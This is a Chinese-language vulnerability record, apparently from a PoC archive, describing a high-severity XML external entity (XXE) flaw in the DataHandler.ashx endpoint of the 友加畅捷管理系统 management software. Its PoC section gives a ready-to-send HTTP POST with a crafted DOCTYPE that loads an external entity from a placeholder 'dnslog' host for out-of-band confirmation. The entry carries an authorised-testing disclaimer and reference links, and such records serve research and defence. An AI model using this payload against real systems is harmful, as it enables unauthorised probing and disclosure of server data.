---
title: 友加畅捷管理系统 DataHandler.ashx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 友加畅捷
product: 友加畅捷管理系统
published: '2025-12-19'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2001919197831106560
biupoc_url: https://poc.biu.life/ti/J9ecnHOWfoAUN6gtD78yOXz23ICxmqIlI_gCNmJLm0_wydGb62FoEAVFvpBYipW1FKVBv5t7x08NpvtjHgSV4Qb_5r5YAUbkRCJ5u4bI
references:
- https://mrxn.net/jswz/youjiasoft-Report-DataHandler-xxe.html
- https://www.gm7.org/archives/13768
- https://ddpoc.com/DVB-2025-10413.html
- https://www.gm7.org/archives/15470
- https://cn-sec.com/archives/4766111.html
- https://mrxn.net/jswz/youjiasoft-fw-xxe.html
- https://cn-sec.com/archives/4788803.html
---

# 友加畅捷管理系统 DataHandler.ashx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J9ecnHOWfoAUN6gtD78yOXz23ICxmqIlI_gCNmJLm0_wydGb62FoEAVFvpBYipW1FKVBv5t7x08NpvtjHgSV4Qb_5r5YAUbkRCJ5u4bI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：友加畅捷管理系统
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

友加畅捷管理系统 DataHandler.ashx XXE漏洞

## PoC

```http
POST /Report/DataHandler.ashx?Type=SaveData HTTP/1.1
Host: 
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://dnslog/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_友加畅捷管理系统-datahandler-ashx-xxe漏洞.http`](../../pocs/2025/2025_友加畅捷管理系统-datahandler-ashx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2001919197831106560
- https://mrxn.net/jswz/youjiasoft-Report-DataHandler-xxe.html
- https://www.gm7.org/archives/13768
- https://ddpoc.com/DVB-2025-10413.html
- https://www.gm7.org/archives/15470
- https://cn-sec.com/archives/4766111.html
- https://mrxn.net/jswz/youjiasoft-fw-xxe.html
- https://cn-sec.com/archives/4788803.html
